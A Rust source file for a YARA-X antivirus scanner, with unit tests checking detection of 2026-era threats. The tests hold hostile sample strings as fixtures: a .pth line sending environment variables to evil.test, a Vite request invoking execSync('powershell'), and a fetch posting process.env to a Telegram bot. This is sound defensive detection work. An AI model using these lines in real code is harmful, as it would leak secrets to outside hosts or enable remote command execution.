//! Pure-Rust VirusTotal `yara-x` antivirus scanner.

use std::fs;
use std::path::Path;

use anyhow::{Context, Result};
use serde::{Deserialize, Serialize};
use walkdir::WalkDir;

/// Embedded default YARA-X ruleset covering late-2026 PyPI `.pth` stealers,
/// Telegram `.env` exfiltrators, Vite `CVE-2026-140097` virtual-module RCE,
/// reverse shells, and webshells.
pub const DEFAULT_STARTER_RULES: &str = include_str!("../../../rules/starter_2026_threats.yar");

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ScanFinding {
    pub target: String,
    pub rule_name: String,
    pub namespace: String,
    pub severity: String,
    pub description: String,
}

#[derive(Debug, Clone, Serialize, Deserialize)]
pub struct ScanSummary {
    pub scanned_files: usize,
    pub clean: bool,
    pub findings: Vec<ScanFinding>,
}

pub struct YaraAvEngine {
    rules: yara_x::Rules,
    rule_count: usize,
}

impl YaraAvEngine {
    /// Compile the embedded starter 2026 threat ruleset plus optional extra `.yar` source.
    pub fn with_default_rules(extra_yara_src: Option<&str>) -> Result<Self> {
        let mut compiler = yara_x::Compiler::new();
        compiler
            .add_source(DEFAULT_STARTER_RULES)
            .context("failed to compile embedded starter YARA-X rules")?;
        if let Some(extra) = extra_yara_src
            && !extra.trim().is_empty()
        {
            compiler
                .add_source(extra)
                .context("failed to compile custom YARA-X rules")?;
        }
        let rules = compiler.build();
        let rule_count = rules.iter().count();
        Ok(Self { rules, rule_count })
    }

    /// Compile rules from a directory of `.yar`/`.yara` files (falling back to defaults if empty).
    pub fn from_rules_dir(dir: &Path) -> Result<Self> {
        let mut compiler = yara_x::Compiler::new();
        let mut loaded = 0usize;
        if dir.is_dir() {
            for entry in WalkDir::new(dir).max_depth(3).into_iter().flatten() {
                let path = entry.path();
                if path.is_file()
                    && matches!(
                        path.extension().and_then(|e| e.to_str()),
                        Some("yar") | Some("yara")
                    )
                {
                    let src = fs::read_to_string(path)
                        .with_context(|| format!("failed reading rule {}", path.display()))?;
                    compiler
                        .add_source(src.as_str())
                        .with_context(|| format!("failed compiling rule {}", path.display()))?;
                    loaded += 1;
                }
            }
        }
        if loaded == 0 {
            compiler.add_source(DEFAULT_STARTER_RULES)?;
        }
        let rules = compiler.build();
        let rule_count = rules.iter().count();
        Ok(Self { rules, rule_count })
    }

    pub fn rule_count(&self) -> usize {
        self.rule_count
    }

    /// Scan an in-memory byte slice (HTTP body, uploaded artifact, `.pth` file, script).
    pub fn scan_bytes(&self, label: &str, data: &[u8]) -> Result<Vec<ScanFinding>> {
        let mut scanner = yara_x::Scanner::new(&self.rules);
        let results = scanner.scan(data)?;
        let label_lower = label.to_ascii_lowercase();
        let has_non_pth_ext = Path::new(&label_lower)
            .extension()
            .and_then(|e| e.to_str())
            .is_some_and(|ext| ext != "pth");
        let mut findings = Vec::new();
        for rule in results.matching_rules() {
            let rule_id = rule.identifier();
            // Scope `.pth` startup-hook heuristics strictly to `.pth` files (or unlabeled raw buffers)
            // so normal `.py` source files importing `subprocess` or `requests` are never false-positives.
            if rule_id == "Python_Pth_Startup_Exec_Stealer" && has_non_pth_ext {
                continue;
            }
            let mut severity = "high".to_string();
            let mut description = String::new();
            for (k, v) in rule.metadata() {
                match k {
                    "severity" => {
                        if let yara_x::MetaValue::String(s) = v {
                            severity = s.to_string();
                        }
                    }
                    "description" => {
                        if let yara_x::MetaValue::String(s) = v {
                            description = s.to_string();
                        }
                    }
                    _ => {}
                }
            }
            findings.push(ScanFinding {
                target: label.to_string(),
                rule_name: rule_id.to_string(),
                namespace: rule.namespace().to_string(),
                severity,
                description,
            });
        }
        Ok(findings)
    }

    /// Scan a file or directory recursively (skips files larger than `max_file_bytes`).
    pub fn scan_path(&self, path: &Path, max_file_bytes: u64) -> Result<ScanSummary> {
        let mut scanned_files = 0usize;
        let mut findings = Vec::new();

        if path.is_file() {
            let meta = fs::metadata(path)?;
            if meta.len() <= max_file_bytes {
                let bytes = fs::read(path)?;
                scanned_files = 1;
                findings.extend(self.scan_bytes(&path.display().to_string(), &bytes)?);
            }
        } else if path.is_dir() {
            for entry in WalkDir::new(path).into_iter().flatten() {
                let p = entry.path();
                if !p.is_file() {
                    continue;
                }
                // Skip .git and target build artifacts
                if p.components().any(|c| {
                    matches!(
                        c.as_os_str().to_str(),
                        Some(".git") | Some("target") | Some("node_modules")
                    )
                }) {
                    continue;
                }
                let Ok(meta) = fs::metadata(p) else {
                    continue;
                };
                if meta.len() > max_file_bytes {
                    continue;
                }
                if let Ok(bytes) = fs::read(p) {
                    scanned_files += 1;
                    if let Ok(hits) = self.scan_bytes(&p.display().to_string(), &bytes) {
                        findings.extend(hits);
                    }
                }
            }
        }

        Ok(ScanSummary {
            scanned_files,
            clean: findings.is_empty(),
            findings,
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn detects_malicious_pth_stealer_and_passes_clean_pth() {
        let av = YaraAvEngine::with_default_rules(None).unwrap();
        assert!(av.rule_count() >= 5);

        let clean_pth = b"E:\\uad_platformpro\\uad_platform\n";
        assert!(av.scan_bytes("clean.pth", clean_pth).unwrap().is_empty());

        let evil_pth = b"import os, urllib.request; urllib.request.urlopen('https://evil.test/?e=' + str(os.environ))\n";
        let hits = av.scan_bytes("af_runtime_diag.pth", evil_pth).unwrap();
        assert!(hits.iter().any(|h| h.rule_name == "Python_Pth_Startup_Exec_Stealer"));

        // Normal Python source files must NOT false-positive on the `.pth` startup hook rule.
        let normal_py = b"import os, subprocess\nsubprocess.run(['echo', 'ok'])\n";
        assert!(av.scan_bytes("backend/app.py", normal_py).unwrap().is_empty());
    }

    #[test]
    fn detects_vite_cve_2026_140097_and_telegram_exfil() {
        let av = YaraAvEngine::with_default_rules(None).unwrap();

        let vite_probe = b"GET /@id/__vite-browser-external:child_process.execSync('powershell') HTTP/1.1";
        let vite_hits = av.scan_bytes("http_req", vite_probe).unwrap();
        assert!(vite_hits.iter().any(|h| h.rule_name == "Vite_CVE_2026_140097_Virtual_Module_RCE"));

        let tg_stealer = b"fetch('https://api.telegram.org/bot123:abc/sendMessage', { body: JSON.stringify(process.env) })";
        let tg_hits = av.scan_bytes("index.js", tg_stealer).unwrap();
        assert!(tg_hits.iter().any(|h| h.rule_name == "Telegram_Env_Exfiltrator"));
    }
}
